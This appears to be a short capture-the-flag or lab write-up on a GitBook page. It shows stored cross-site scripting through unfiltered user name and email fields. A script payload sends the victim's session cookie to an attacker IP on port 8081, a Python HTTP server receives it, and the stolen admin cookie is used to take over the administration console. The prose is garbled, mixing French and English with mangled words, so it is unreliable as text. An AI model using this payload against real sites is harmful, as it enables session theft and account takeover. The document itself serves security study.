---
icon: code
hidden: true
noIndex: true
noRobotsIndex: true
---

# XSS Session Cookie Stealing

## XSS

L’application accepte the fields _nom d’user_ et _email_ sans filtrage approprié. This allows l’injection de scripts malveillants.

<figure><img src="../../.gitbook/assets/{7E675F74-A87C-400F-8F48-032113ADFC7A}.png" alt=""><figcaption></figcaption></figure>

**Payload XSS**

We crée a user with the nom suivant :

```javascript
<script>document.location='http://10.10.14.154:8081/?c='+document.cookie;</script>
```

**Réceptiwe of the cookie admin**

We listener sur port 8081 :

```bash
python -m http.server 8081
```

<figure><img src="../../.gitbook/assets/{D2B4E367-F711-49BC-8357-6FCD46C36B45}.png" alt=""><figcaption></figcaption></figure>

Once the cookie capturé, we obtient the sessiwe de l’administrateur :

<figure><img src="../../.gitbook/assets/image (2934).png" alt=""><figcaption></figcaption></figure>

We modifie notre cookie de sessiwe to celui de l’admin et accédons to the **consothe d'administration**.

<figure><img src="../../.gitbook/assets/image (2935).png" alt=""><figcaption></figcaption></figure>
